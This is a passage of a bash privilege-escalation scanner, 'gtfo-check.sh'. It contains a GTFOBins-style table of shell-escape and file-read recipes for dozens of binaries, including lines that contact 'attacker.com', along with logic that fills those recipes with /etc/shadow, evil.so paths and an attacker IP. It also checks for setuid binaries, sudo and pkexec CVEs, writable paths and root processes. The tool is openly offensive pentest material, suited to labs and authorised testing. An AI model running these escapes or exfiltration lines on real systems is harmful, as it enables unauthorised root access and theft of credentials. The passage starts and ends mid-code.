    tcpdump) echo 'echo /path/to/command >/path/to/temp-file
chmod +x /path/to/temp-file
tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /path/to/temp-file -Z root' ;;
    tcsh) echo 'tcsh' ;;
    tdbtool) echo 'tdbtool
! /bin/sh' ;;
    tee) echo 'echo DATA | tee /path/to/output-file' ;;
    telnet) echo 'telnet
!/bin/sh' ;;
    terraform) echo 'terraform console
file("/path/to/input-file")' ;;
    tex) echo 'tex --shell-escape '\''\\immediate\\write18{/bin/sh}'\''' ;;
    tftp) echo 'tftp attacker.com
get /path/to/input-file' ;;
    tic) echo 'tic -C /path/to/input-file' ;;
    time) echo 'time /bin/sh' ;;
    timedatectl) echo 'timedatectl list-timezones' ;;
    timeout) echo 'timeout 0 /bin/sh' ;;
    tmate) echo 'tmate -c /bin/sh' ;;
    tmux) echo 'tmux -c /bin/sh' ;;
    top) echo 'echo -e '\''pipe\\tx\\texec /bin/sh 1>&0 2>&0'\'' >>~/.config/procps/toprc
top
# press return twice
reset' ;;
    torify) echo 'torify /bin/sh' ;;
    torsocks) echo 'torsocks /bin/sh' ;;
    troff) echo 'troff /path/to/input-file' ;;
    tsc) echo 'tsc /path/to/input-file.ts' ;;
    ul) echo 'ul /path/to/input-file' ;;
    unexpand) echo 'unexpand -t999 /path/to/input-file' ;;
    uniq) echo 'uniq /path/to/input-file' ;;
    unshare) echo 'unshare /bin/sh' ;;
    unsquashfs) echo 'unsquashfs shell
./squashfs-root/sh -p' ;;
    unzip) echo 'unzip -K shell.zip
./sh -p' ;;
    update-alternatives) echo 'echo DATA >/path/to/temp-file
update-alternatives --force --install /path/to/output-file x /path/to/temp-file 0' ;;
    urlget) echo 'urlget - /path/to/input-file' ;;
    uuencode) echo 'uuencode /path/to/input-file /dev/stdout | uudecode' ;;
    uv) echo 'uv run /bin/sh' ;;
    valgrind) echo 'valgrind /bin/sh' ;;
    varnishncsa) echo 'varnishncsa -g request -q '\''ReqURL ~ "/xxxxxxxxxx"'\'' -F '\''%{yyy}i'\'' -w /path/to/output-file' ;;
    vi) echo 'vi -c '\'':!/bin/sh'\'' /dev/null' ;;
    vigr) echo 'vigr' ;;
    vim) echo 'vim -c '\'':!/bin/sh'\'' /dev/null' ;;
    vipw) echo 'vipw' ;;
    virsh) echo 'cat >/path/to/temp-file.xml <<EOF
<domain type='\''kvm'\''>
  <name>x</name>
  <os>
    <type arch='\''x86_64'\''>hvm</type>
  </os>
  <memory unit='\''KiB'\''>1</memory>
  <devices>
    <interface type='\''ethernet'\''>
      <script path='\''/path/to/command'\''/>
    </interface>
  </devices>
</domain>
EOF
virsh -c qemu:///system create /path/to/temp-file.xml
virsh -c qemu:///system destroy x' ;;
    w3m) echo 'w3m -dump /path/to/input-file' ;;
    wall) echo 'wall --nobanner /path/to/input-file' ;;
    watch) echo 'watch -x /bin/sh -c '\''reset; exec /bin/sh 1>&0 2>&0'\''' ;;
    wc) echo 'wc --files0-from /path/to/input-file' ;;
    wg-quick) echo 'cat >/path/to/temp-file.conf <<EOF
[Interface]
PostUp = /bin/sh
EOF

wg-quick up /path/to/temp-file.conf' ;;
    wget) echo 'echo -e '\''#!/bin/sh\\n/bin/sh 1>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
wget --use-askpass=/path/to/temp-file 0' ;;
    whiptail) echo 'whiptail --textbox --scrolltext /path/to/input-file 0 0' ;;
    whois) echo 'whois -h attacker.com -p 12345 x' ;;
    wish) echo 'wish' ;;
    xargs) echo 'xargs -a /dev/null /bin/sh' ;;
    xdg-user-dir) echo 'xdg-user-dir '\''}; /bin/sh #'\''' ;;
    xdotool) echo 'xdotool exec --sync /bin/sh' ;;
    xmodmap) echo 'xmodmap -v /path/to/input-file' ;;
    xmore) echo 'xmore /path/to/input-file' ;;
    xpad) echo 'xpad -f /path/to/input-file' ;;
    xxd) echo 'xxd /path/to/input-file | xxd -r' ;;
    xz) echo 'xz -c /path/to/input-file | xz -d' ;;
    yarn) echo 'yarn exec /bin/sh' ;;
    yash) echo 'yash' ;;
    yelp) echo 'yelp man:/path/to/input-file' ;;
    yt-dlp) echo 'yt-dlp '\''https://www.youtube.com/watch?v=xxxxxxxxxxx'\'' --exec '\''/bin/sh #'\''' ;;
    yum) echo 'yum localinstall -y x-1.0-1.noarch.rpm' ;;
    zathura) echo 'zathura
:! /bin/sh -c '\''exec /bin/sh 0<&1'\''' ;;
    zcat) echo 'zcat -f /path/to/input-file' ;;
    zgrep) echo 'grep '\'''\'' /path/to/input-file' ;;
    zic) echo 'echo '\''Rule Jordan 0 1 xxx Jan lastSun 2 1:00d -'\'' >/path/to/temp-file
echo '\''Zone Test 2:00 Jordan CE%sT'\'' >>/path/to/temp-file
zic -d . -y /path/to/command /path/to/temp-file' ;;
    zip) echo 'zip /path/to/temp-file /etc/hosts -T -TT '\''/bin/sh #'\''' ;;
    zless) echo 'zless /path/to/input-file' ;;
    zsh) echo 'zsh' ;;
    zsoelim) echo 'zsoelim /path/to/input-file' ;;
    zypper) echo 'cp /bin/sh /usr/lib/zypper/commands/zypper-x
zypper x' ;;
  esac
}


# ========== SCAN ==========
LHOST="${LHOST:-10.10.14.1}"
LPORT="${LPORT:-4444}"
VERBOSE=0
WATCH=0          # --scan-watch=N: seconds of process watching inside the normal scan
WATCH_MIN=""     # --watch [minutes]: process watch only (pspy-style), then exit
# Pause between two /proc sweeps of --watch. Lower catches shorter-lived
# processes and costs more CPU. Override per run: WATCH_SLEEP=0.02 ./gtfo-check.sh --watch
WATCH_SLEEP="${WATCH_SLEEP:-0.01}"

case " $* " in *" --no-color "*) RED=''; GREEN=''; YELLOW=''; CYAN=''; BOLD=''; NC='' ;; esac
while [ $# -gt 0 ]; do
    arg="$1"
    case "$arg" in
        -v|--verbose) VERBOSE=1 ;;
        --watch)      # watch_procs runs (and exits) below, once the helpers it uses exist
                      case "${2:-}" in ''|*[!0-9]*) WATCH_MIN=5 ;; *) shift; WATCH_MIN="${1:-5}" ;; esac ;;
        --watch=*)    WATCH_MIN=${arg#--watch=}
                      case "$WATCH_MIN" in ''|*[!0-9]*) echo "--watch needs a number of minutes" >&2; exit 2 ;; esac ;;
        --scan-watch) WATCH=60 ;;
        --scan-watch=*) WATCH=${arg#--scan-watch=}
                      case "$WATCH" in ''|*[!0-9]*) echo "--scan-watch needs a number of seconds" >&2; exit 2 ;; esac ;;
        --no-color)   RED=''; GREEN=''; YELLOW=''; CYAN=''; BOLD=''; NC='' ;;
        -h|--help)
            cat <<'USAGE'
gtfo-check — Linux privilege escalation scanner

Usage: gtfo-check.sh [options]

  -v, --verbose   Also print recon context (kernel, mounts, root procs, all caps)
      --no-color  Disable ANSI colors (for piping to a file)
      --watch [MIN]  Only watch for new processes for MIN minutes (default 5),
                  like pspy: prints every new process with time, UID and command
                  line, then sums up what repeats and how often. A command root
                  repeats is reported as CRITICAL. Type q (q + Enter in a
                  shell without a terminal) to stop early and get the summary.
                  WATCH_SLEEP=0.01 sets the pause between sweeps (seconds).
      --scan-watch[=N]  During the normal scan, also watch the process list for
                  N seconds (default 60) and report new root processes
  -h, --help      Show this help

Environment:
  LHOST=10.10.14.1   Attacker IP substituted into reverse-shell / upload commands
  LPORT=4444         Attacker port for the same

This script only ENUMERATES. It reads files and prints the commands you would
run yourself; it never writes to the target or launches a payload.

Output: findings ranked CRITICAL -> HIGH -> MEDIUM -> INFO, followed by a
plain copy-paste block containing only the commands.
USAGE
            exit 0 ;;
    esac
    shift
done

ME=$(id -un 2>/dev/null || whoami 2>/dev/null)
MY_GROUPS=$(id -Gn 2>/dev/null)
MY_UID=$(id -u 2>/dev/null)
# Service accounts (www-data from a web shell, daemons) often have no HOME set.
# An empty HOME would turn every "$HOME/*" filter below into "/*", which matches everything.
case "${HOME:-}" in /?*) ;; *) HOME=$(awk -F: -v u="$ME" '$1==u{print $6; exit}' /etc/passwd 2>/dev/null) ;; esac
case "${HOME:-}" in /?*) ;; *) HOME=/nonexistent-home ;; esac
export HOME

# The scan takes a while; look at the process list several times along the way
# so that a job which runs for a few seconds is still seen.
PS_SNAPS=""
ps_snap() {
    PS_SNAPS=$(printf '%s\n%s\n' "$PS_SNAPS" "$(ps -eo user=,args= 2>/dev/null | cut -c1-400)" | awk 'NF && !seen[$0]++')
}
ps_snap

# Running as root: every writable-path check trivially matches and buries the
# output in noise. Report only what is useful for looting/pivoting instead.
IS_ROOT=0
[ "$MY_UID" = "0" ] && IS_ROOT=1

FINDINGS=$(mktemp "${TMPDIR:-/tmp}/gtfo.XXXXXX") || exit 1
trap 'rm -f "$FINDINGS" 2>/dev/null || :' EXIT INT TERM

# ---------- finding store (temp file: survives subshells/pipes) ----------
_b64() { printf '%s' "$1" | base64 2>/dev/null | tr -d '\n'; }
_unb64() { printf '%s' "$1" | base64 -d 2>/dev/null || printf '%s' "$1" | base64 -D 2>/dev/null; }

# add_finding SEV "title" "detail" "commands"
add_finding() {
    local sev="$1" n
    case "$2" in
        Credentials\ in*/node_modules*/*|Credentials\ in*/package.json*|Credentials\ in*/package-lock.json*|Credentials\ in*/yarn.lock|Credentials\ in*/composer.lock|Credentials\ in*/mime-db/*|Credentials\ in*/openssl*.cnf|Credentials\ in*/vendor/*)
            return 0 ;;
    esac
    case "$sev" in
        CRIT) n=0 ;;
        HIGH) n=1 ;;
        MED)  n=2 ;;
        *)    n=3; sev=INFO ;;
    esac
    printf '%s|%s|%s|%s|%s\n' \
        "$n" "$sev" "$(_b64 "$2")" "$(_b64 "$3")" "$(_b64 "$4")" >> "$FINDINGS"
}

# Severity from GTFOBins function list
sev_for_funcs() {
    case "$1" in
        *shell*|*privilege-escalation*|*library-load*) echo CRIT ;;
        *file-write*|*file-read*)                     echo HIGH ;;
        *)                                            echo MED  ;;
    esac
}

# Turn GTFOBins placeholders into runnable commands.
# The lookup tables are written for `echo -e`, so backslashes are doubled
# (\\; \\n \\immediate). Unescape once here so both the report and the
# copy-paste block emit the real command text.
realize() {
    local c
    c=$(printf '%b' "$1")
    c=${c//\/path\/to\/input-file/\/etc\/shadow}
    c=${c//\/path\/to\/file-input/\/etc\/shadow}
    c=${c//\/path\/to\/input/\/etc\/shadow}
    c=${c//\/path\/to\/output-file/\/tmp\/out}
    c=${c//\/path\/to\/output-dir\//\/tmp\/}
    c=${c//\/path\/to\/output-dir/\/tmp}
    c=${c//\/path\/to\/temp-dir\//\/tmp\/}
    c=${c//\/path\/to\/temp-dir/\/tmp}
    c=${c//\/path\/to\/temp-file/\/tmp\/x}
    c=${c//\/path\/to\/CMakeLists.txt/\/tmp\/CMakeLists.txt}
    c=${c//\/path\/to\/wordlist/\/tmp\/wordlist}
    c=${c//\/path\/to\/hash/\/tmp\/hash}
    c=${c//\/path\/to\/command/\/tmp\/payload.sh}
    c=${c//\/path\/to\/lib.so/\/tmp\/evil.so}
    c=${c//\/path\/to\/script.rb/\/tmp\/x.rb}
    c=${c//\/path\/to\/script.pl/\/tmp\/x.pl}
    c=${c//\/path\/to\/ld.so/\/lib64\/ld-linux-x86-64.so.2}
    c=${c//\/path\/to\/dir\//\/tmp\/}
    c=${c//\/path\/to\//\/tmp\/}
    c=${c//attacker.com/$LHOST}
    printf '%s' "$c"
}

# Default SUID/SGID binaries: present on every distro, not privesc by themselves
is_default_setuid() {
    case "$1" in
        su|sudo|sudoedit|mount|umount|passwd|chsh|chfn|newgrp|gpasswd|chage|expiry\
        |pkexec|polkit-agent-helper-1|dbus-daemon-launch-helper|fusermount|fusermount3\
        |ping|ping6|traceroute6.iputils|mount.nfs|mount.cifs|ntfs-3g|snap-confine\
        |unix_chkpwd|pam_timestamp_check|utempter|libexec|ssh-keysign|wall|write\
        |bsd-write|dotlockfile|crontab|mlocate|locate|postdrop|postqueue|mailq\
        |sendmail|Xorg.wrap|vmware-user-suid-wrapper|dmcrypt-get-device|exim4) return 0 ;;
    esac
    return 1
}

# ver_lt A B -> true when version A is older than B. sort -V handles the
# trailing patch letter in sudo versions like 1.9.5p2 correctly.
ver_lt() {
    [ "$1" = "$2" ] && return 1
    [ "$(printf '%s\n%s\n' "$1" "$2" | sort -V 2>/dev/null | head -1)" = "$1" ]
}

# Binaries that ship setuid on every distro but still carry a well-known local
# privesc CVE. Whitelisting them outright is how a vulnerable build stays
# invisible — the same mistake as skipping anything absent from GTFOBins — so
# the version is actually compared and only an unfixed one is reported.
# pkg_fixed PACKAGE CVE -> true when the package changelog says the CVE is patched
pkg_fixed() {
    local f
    for f in /usr/share/doc/"$1"/changelog.Debian.gz /usr/share/doc/"$1"/changelog.gz; do
        [ -r "$f" ] && zcat "$f" 2>/dev/null | grep -q -- "$2" && return 0
    done
    command -v rpm >/dev/null 2>&1 && rpm -q --changelog "$1" 2>/dev/null | grep -q -- "$2" && return 0
    return 1
}

OLDVER=""
oldver() { OLDVER="${OLDVER}$1
"; }
check_cve_setuid() {
    local b="$1" file="$2" v
    case "$b" in
        pkexec)
            v=$("$file" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+' | head -1)
            [ -n "$v" ] || return 0
            ver_lt "$v" "0.120" || return 0
            [ -n "$PKG_MGR" ] && [ -n "$(pkg_owner "$file")" ] && return 0   # check_polkit decides from the package
            oldver "pkexec $v: CVE-2021-4034 (PwnKit), if not backported" ;;
        sudo)
            v=$("$file" --version 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+(p[0-9]+)?' | head -1)
            [ -n "$v" ] || return 0
            # newer flaws first: they hit current distributions
            if ! ver_lt "$v" "1.9.14" && ver_lt "$v" "1.9.17p1" && { [ -z "$(pkg_owner "$file")" ] || ! pkg_fixed sudo CVE-2025-32463; }; then
                add_finding HIGH "sudo $v is in the CVE-2025-32463 range (chroot option, 1.9.14 to 1.9.17)" \
                    "$file
Any local user can become root through sudo -R with a crafted nsswitch.conf; no sudo rule is needed.
Fixed in 1.9.17p1. Backports may have patched this build, so check the package version too." \
                    "$file --version | head -1
dpkg -l sudo 2>/dev/null || rpm -q sudo 2>/dev/null"
            fi
            ver_lt "$v" "1.9.5p2" || return 0
            if ! ver_lt "$v" "1.8.8" && ver_lt "$v" "1.9.17p1" && { [ -z "$(pkg_owner "$file")" ] || ! pkg_fixed sudo CVE-2025-32462; }; then
                oldver "sudo $v: CVE-2025-32462 (host option; only with a sudoers rule limited to another host)"
            fi
            [ -n "$(pkg_owner "$file")" ] && pkg_fixed sudo CVE-2021-3156 && return 0
            oldver "sudo $v: CVE-2021-3156 (Baron Samedit), if not backported" ;;
        exim|exim4)
            v=$("$file" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+' | head -1)
            [ -n "$v" ] || return 0
            ver_lt "$v" "4.92" || return 0
            oldver "exim $v: CVE-2019-10149 range (4.87 to 4.91 only)" ;;
        ntfs-3g)
            v=$("$file" --version 2>&1 | grep -oE '20[0-9]{2}\.[0-9]+(\.[0-9]+)?' | head -1)
            [ -n "$v" ] || return 0
            ver_lt "$v" "2017.3.23" || return 0
            oldver "ntfs-3g $v: CVE-2017-0358" ;;
    esac
    return 0
}

# Default SGID binaries. SGID only grants the group's rights, and these ship
# setgid on stock Ubuntu/Debian, so they are not privesc on their own.
is_default_sgid() {
    case "$1" in
        ssh-agent|ssh-keysign|crontab|at|wall|write|bsd-write|expiry|chage\
        |unix_chkpwd|dotlockfile|mlocate|locate|screen-cleanup|utempter\
        |postdrop|postqueue|mailq|sendmail|bsd-mailx|mail.mailutils) return 0 ;;
    esac
    return 1
}

# SGID hands you a group, not uid 0. Only privileged groups are worth CRIT.
sgid_sev() {
    case "$2" in
        root|shadow|disk|docker|lxd|sudo|wheel|adm|kmem) printf '%s' "$1" ;;
        *) case "$1" in
               CRIT|HIGH) printf 'MED' ;;
               *)         printf 'INFO' ;;
           esac ;;
    esac
}

# screen-4.5.0 -> screen   (leaves packaged names like python3.11 alone)
strip_version() { printf '%s' "$1" | sed -E 's/-[0-9]+(\.[0-9]+)*[a-z]?$//'; }
name_version()  { printf '%s' "$1" | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)*' | head -1; }
has_version_in_name() { printf '%s' "$1" | grep -qE '[0-9]+\.[0-9]+'; }

# One batched package-manager query for every setuid/setgid path, because
# per-binary dpkg -S calls are slow. Empty answer later = owned by no package.
PKG_MAP=""
PKG_MGR=""
if command -v dpkg >/dev/null 2>&1; then PKG_MGR=dpkg
elif command -v rpm >/dev/null 2>&1; then PKG_MGR=rpm
elif command -v pacman >/dev/null 2>&1; then PKG_MGR=pacman
fi

# pkg_owner PATH -> package name, "" if unpackaged, "?" if we cannot tell
pkg_owner() {
    [ -n "$PKG_MGR" ] || { printf '?'; return; }
    case "$PKG_MGR" in
        dpkg)   # usrmerge: dpkg may know /usr/bin/su as /bin/su
                { printf '%s\n' "$PKG_MAP" | grep -F -- ": $1"
                  case "$1" in /usr/bin/*|/usr/sbin/*|/usr/lib*) printf '%s\n' "$PKG_MAP" | grep -F -- ": ${1#/usr}" ;; esac
                } | head -1 | cut -d: -f1 ;;
        rpm)    rpm -qf "$1" 2>/dev/null | grep -vi 'not owned' ;;
        pacman) pacman -Qo "$1" 2>/dev/null | awk '{print $5}' ;;
    esac
}

# is_packaged PATH -> true when a package owns the file (so it is stock)
is_packaged() {
    case "$PKG_MGR" in
        dpkg)   dpkg -S "$1" >/dev/null 2>&1 ;;
        rpm)    rpm -qf "$1" >/dev/null 2>&1 ;;
        pacman) pacman -Qo "$1" >/dev/null 2>&1 ;;
        *)      return 1 ;;
    esac
}

# ---------- write access, including replace-by-rename ----------
# A sticky directory only lets you replace entries you own.
_sticky_blocks() {
    [ -k "$1" ] || return 1
    [ -O "$1" ] && return 1
    { [ -e "$2" ] || [ -L "$2" ]; } && [ ! -O "$2" ] && return 0
    return 1
}

# why_writable PATH -> prints why you control what PATH resolves to, or fails.
# Covers a writable file, a writable directory anywhere above it (the entry
# can be renamed and recreated), a path that does not exist yet but can be
# created, and the same again for the symlink-resolved path. Uses the shell's
# own access test, so group membership and ACLs are taken into account.
why_writable() {
    local p="$1" cur parent rp haslink=0
    [ "$IS_ROOT" -eq 1 ] && return 1
    case "$p" in /*) ;; *) return 1 ;; esac
    if [ -e "$p" ] && [ -w "$p" ]; then
        if [ -d "$p" ]; then printf 'directory is writable by you'; else printf 'file is writable by you'; fi
        return 0
    fi
    cur="$p"
    while [ "$cur" != "/" ] && [ -n "$cur" ]; do
        parent=${cur%/*}; [ -z "$parent" ] && parent=/
        [ -L "$cur" ] && haslink=1
        if [ ! -e "$cur" ] && [ ! -L "$cur" ]; then
            if [ -d "$parent" ] && [ -w "$parent" ]; then
                printf 'does not exist, and %s is writable by you (it can be created)' "$parent"
                return 0
            fi
        elif [ -d "$parent" ] && [ -w "$parent" ] && ! _sticky_blocks "$parent" "$cur"; then
            printf '%s is writable by you, so %s can be replaced' "$parent" "$cur"
            return 0
        fi
        cur="$parent"
    done
    if [ "$haslink" -eq 1 ] && [ -z "${2:-}" ]; then
        rp=$(readlink -f "$p" 2>/dev/null)
        if [ -n "$rp" ] && [ "$rp" != "$p" ]; then
            why_writable "$rp" nofollow && { printf ' (via symlink target %s)' "$rp"; return 0; }
        fi
    fi
    return 1
}

# Looks like something that gets executed or loaded rather than read as data.
is_execish() {
    case "$1" in
        *.sh|*.bash|*.py|*.pl|*.rb|*.php|*.js|*.lua|*.so|*.so.*|*.service|*.timer|*.rules|*.conf|*.env) return 0 ;;
    esac
    [ -f "$1" ] && [ -x "$1" ] && return 0
    [ -e "$1" ] || return 1
    return 1
}

# awk program: print "PATH<TAB>LINE" for every absolute path on a non-comment line
ABS_AWK='
/^[ \t]*#/ { next }
{
    s = $0; gsub(/\047/, "\"", s)
    while (match(s, /(^|[ \t"=:;|&(<>,`{\[])\/[A-Za-z0-9._@+\/-]+/)) {
        t = substr(s, RSTART, RLENGTH); sub(/^[^\/]/, "", t)
        s = substr(s, RSTART + RLENGTH)
        sub(/[.,\/]+$/, "", t)
        if (t ~ /^\/\// || length(t) < 2) continue
        if (!seen[t]++) print t "\t" $0
    }
}'

# ---------- recognise a binary that is not called by its usual name ----------
# norm_name NAME TABLE_FN -> the GTFOBins name it corresponds to, if any
norm_name() {
    local n="$1" fn="$2" s
    "$fn" "$n" >/dev/null 2>&1 && { printf '%s' "$n"; return 0; }
    s=$(printf '%s' "$n" | sed -E 's/[0-9.]+$//')
    [ -n "$s" ] && [ "$s" != "$n" ] && "$fn" "$s" >/dev/null 2>&1 && { printf '%s' "$s"; return 0; }
    return 1
}

# identify_binary FILE TABLE_FN -> "name<TAB>how". A renamed copy of find or
# python is still find or python, so compare by link target and by content
# before falling back to a guess from the file name.
identify_binary() {
    local f="$1" fn="$2" b rl cb t size c tok
    b=${f##*/}
    rl=$(readlink -f "$f" 2>/dev/null); cb=${rl##*/}
    if [ -n "$cb" ] && [ "$cb" != "$b" ] && t=$(norm_name "$cb" "$fn"); then
        printf '%s\tlinks to %s' "$t" "$rl"; return 0
    fi
    size=$(stat -c %s "$f" 2>/dev/null)
    if [ -n "$size" ] && [ "$size" -gt 0 ] 2>/dev/null; then
        while IFS= read -r c; do
            [ -n "$c" ] && [ "$c" != "$f" ] || continue
            cmp -s "$c" "$f" 2>/dev/null || continue
            if t=$(norm_name "${c##*/}" "$fn"); then
                printf '%s\tidentical copy of %s' "$t" "$c"; return 0
            fi
        done < <(find /usr/bin /usr/sbin /usr/local/bin -maxdepth 1 -type f -size "${size}c" 2>/dev/null | head -20)
    fi
    for tok in $(printf '%s' "$b" | tr '._-' '   '); do
        [ "${#tok}" -ge 3 ] || continue
        if t=$(norm_name "$tok" "$fn"); then
            printf '%s\tguessed from the file name' "$t"; return 0
        fi
    done
    return 1
}

# recipe_for PATH NAME RECIPE -> recipe with the real path instead of the bare
# name, when the binary is not what "NAME" resolves to through PATH
recipe_for() {
    local file="$1" name="$2" r="$3"
    if [ "$(command -v "$name" 2>/dev/null)" != "$file" ]; then
        case "$r" in "$name "*) r="$file ${r#"$name "}" ;; "$name") r="$file" ;; esac
    fi
    printf '%s' "$r"
}

# elf_notes FILE -> lines describing loader and PATH weaknesses of a custom
# setuid program. Reads the file only (readelf/strings); it is never executed.
LDCACHE=""
elf_notes() {
    local f="$1" dyn rp d r lib lp strs cmds origin
    head -c 4 "$f" 2>/dev/null | grep -q 'ELF' || return 0
    if command -v readelf >/dev/null 2>&1; then
        dyn=$(readelf -d "$f" 2>/dev/null)
        origin=$(dirname "$(readlink -f "$f" 2>/dev/null)")
        rp=$(printf '%s\n' "$dyn" | grep -E '\((RPATH|RUNPATH)\)' | sed -E 's/.*\[(.*)\].*/\1/' | tr ':' '\n')
        while IFS= read -r d; do
            [ -n "$d" ] || continue
            d=${d//\$ORIGIN/$origin}; d=${d//\$\{ORIGIN\}/$origin}
            case "$d" in
                /*) d=$(readlink -m "$d" 2>/dev/null || printf '%s' "$d")
                    r=$(why_writable "$d") && printf 'library search path %s (RPATH/RUNPATH): %s\n' "$d" "$r" ;;
                *)  printf 'library search path "%s" (RPATH/RUNPATH) is relative: resolved from the directory it is started in\n' "$d" ;;
            esac
        done <<< "$rp"
        [ -n "$LDCACHE" ] || LDCACHE=$(ldconfig -p 2>/dev/null)
        while IFS= read -r lib; do
            [ -n "$lib" ] || continue
            lp=$(printf '%s\n' "$LDCACHE" | awk -v l="$lib" '$1==l {print $NF; exit}')
            [ -n "$lp" ] || continue
            r=$(why_writable "$lp") && printf 'loads library %s: %s\n' "$lp" "$r"
        done <<< "$(printf '%s\n' "$dyn" | grep '(NEEDED)' | sed -E 's/.*\[(.*)\].*/\1/')"
    fi
    strs=$( { strings -n 3 "$f" 2>/dev/null || grep -aoE '[[:print:]]{3,}' "$f" 2>/dev/null; } | head -5000)
    if printf '%s\n' "$strs" | grep -qxE 'strcpy|strcat|sprintf|gets|scanf|__isoc99_scanf|vsprintf'; then
        printf 'uses unbounded copy functions (%s)%s\n' \
            "$(printf '%s\n' "$strs" | grep -xE 'strcpy|strcat|sprintf|gets|scanf|__isoc99_scanf|vsprintf' | sort -u | tr '\n' ' ')" \
            "$(printf '%s\n' "$strs" | grep -q '__stack_chk_fail' || printf ' and has no stack protector')"
    fi
    local ex=0 ap n=0
    printf '%s\n' "$strs" | grep -qxE 'system|popen|execl|execle|execlp|execv|execve|execvp|execvpe|posix_spawn|posix_spawnp|dlopen' && ex=1
    # absolute paths named inside the program that you can create or change
    while IFS= read -r ap; do
        [ -n "$ap" ] || continue
        case "$ap" in
            /lib/*|/lib32/*|/lib64/*|/usr/*|/proc/*|/dev/*|/sys/*|/bin/*|/sbin/*|/etc/ld.so*|*%*|*/|"$f") continue ;;
        esac
        [ -d "$ap" ] && continue
        r=$(why_writable "$ap") || continue
        if [ "$ex" -eq 1 ]; then
            printf 'uses the path %s: %s\n    it also calls system()/exec*(): if this is what it runs or loads, your file runs with its rights\n' "$ap" "$r"
        else
            printf 'opens the path %s: %s\n' "$ap" "$r"
        fi
        n=$((n + 1)); [ "$n" -ge 4 ] && break
    done <<< "$(printf '%s\n' "$strs" | grep -oE '/[A-Za-z0-9_.@+-]+(/[A-Za-z0-9_.@+-]+)+' | awk '!s[$0]++' | head -40)"
    if printf '%s\n' "$strs" | grep -qxE 'system|popen|execlp|execvp|execvpe'; then
        # every string that starts with a word found through PATH is a command it may run
        cmds=$(printf '%s\n' "$strs" | grep -E '^[a-z][a-z0-9_.+-]{1,24}( |$)' | grep -vE '^(lib|ld-|GLIBC|GCC|crt|main|stdin|stdout|stderr|exit|free|read|write|open|close|printf|puts|system|popen|setuid|setgid)' \
            | awk '!seen[$1]++' | head -40 | while IFS= read -r cl; do
                cw=${cl%% *}
                case "$(command -v "$cw" 2>/dev/null)" in /*) printf '%s\n' "$cl" ;; esac
            done | head -6)
        if [ -n "$cmds" ]; then
            printf 'runs commands through system()/exec*p() without a path, so they resolve through your PATH:\n'
            printf '%s\n' "$cmds" | sed 's/^/    /'
        fi
    fi
}

# Accounts a recovered password is worth trying on.
LOGIN_USERS=$(awk -F: '$7 !~ /(nologin|false|sync|shutdown|halt)$/ && $7 != "" {print $1}' /etc/passwd 2>/dev/null | grep -vx "$ME" | tr '\n' ' ')
ADMIN_MEMBERS=$(for g in sudo wheel admin docker lxd; do
    m=$(awk -F: -v g="$g" '$1==g && $4!="" {print $4}' /etc/group 2>/dev/null)
    [ -n "$m" ] && printf '%s: %s; ' "$g" "$m"
done)
reuse_hint() {
    printf 'Try it with: sudo -l (as %s)  and  su - <user> for: %s' "$ME" "$LOGIN_USERS"
}

# Resolve a path from a crontab line to a real, writable, regular file.
# Without this, the "> /dev/null 2>&1" present in almost every cron line is
# reported as a writable root-executed script.
resolve_script() {
    local p
    p=$(readlink -f "$1" 2>/dev/null) || return 1
    [ -n "$p" ] || return 1
    [ -f "$p" ] || return 1
    case "$p" in /dev/*|/proc/*|/sys/*) return 1 ;; esac
    [ -w "$p" ] || return 1
    printf '%s' "$p"
}

header() {
    echo ""
    echo -e "${BOLD}${CYAN}━━━ $1 ${NC}"
}

# cap_list MAX <<< "lines"  — truncate a detail list so it never floods the report
cap_list() {
    local max="$1" input n
    input=$(cat)
    n=$(printf '%s\n' "$input" | grep -c .)
    printf '%s\n' "$input" | head -n "$max" | sed 's/^/  /'
    [ "$n" -gt "$max" ] && printf '  ... and %s more\n' "$((n - max))"
}


# Interpreter library trees: every program in that language loads from here.
LIB_ROOTS="/usr/lib/python* /usr/lib64/python* /usr/local/lib/python* /usr/lib/pymodules /usr/lib/pypy* /usr/lib/perl* /usr/lib/*/perl* /usr/share/perl* /usr/local/lib/perl* /usr/local/share/perl* /usr/lib/ruby* /usr/lib64/ruby* /usr/share/ruby* /usr/local/lib/ruby* /usr/local/share/ruby* /var/lib/gems"

# script_import_hits FILE: for a readable Python script, print the library files
# behind its import lines that you can write ("module -> file"). Reads only.
script_import_hits() {
    local f="$1" mods m mf
    [ -f "$f" ] && [ -r "$f" ] || return 1
    case "$f" in *.py) ;; *) head -c 80 "$f" 2>/dev/null | head -1 | grep -q python || return 1 ;; esac
    mods=$(grep -E '^[[:space:]]*(import|from)[[:space:]]+[A-Za-z_]' "$f" 2>/dev/null \
        | sed -E 's/^[[:space:]]*from[[:space:]]+([A-Za-z0-9_.]+).*/\1/; s/^[[:space:]]*import[[:space:]]+//; s/[[:space:]]+as[[:space:]]+[A-Za-z0-9_]+//g' \
        | tr ',' '\n' | sed -E 's/[[:space:]]//g; s/\..*//' | grep -E '^[A-Za-z_][A-Za-z0-9_]*$' | sort -u | head -40)
    [ -n "$mods" ] || return 1
    for m in $mods; do
        # shellcheck disable=SC2086
        for mf in $(find $LIB_ROOTS "$(dirname "$f")" -maxdepth 3 \( -name "$m.py" -o -path "*/$m/__init__.py" \) 2>/dev/null | head -8); do
            [ -w "$mf" ] && printf '%s -> %s\n' "$m" "$mf"
        done
    done | sort -u | grep .
}

# ======================= PROCESS WATCH (pspy in bash) ==============
# Reads /proc in a tight loop and prints every process that was not there on
# the sweep before. Nothing is started, changed or written.
watch_procs() {
    local minutes="${1:-5}" end now ts pid uid ppid cmd comm k v rest key p n
    local -A seen pwname first last count
    case "$minutes" in ''|*[!0-9]*) minutes=5 ;; esac
    if [ "${BASH_VERSINFO[0]:-0}" -lt 4 ]; then
        echo "--watch needs bash 4 or newer" >&2; return 1
    fi
    while IFS=: read -r k _ v _; do [ -n "$v" ] && pwname[$v]=$k; done < /etc/passwd 2>/dev/null
    _now() { if [ "${BASH_VERSINFO[0]}${BASH_VERSINFO[1]}" -ge 42 ]; then printf -v "$1" '%(%s)T' -1; else printf -v "$1" '%s' "$(date +%s)"; fi; }
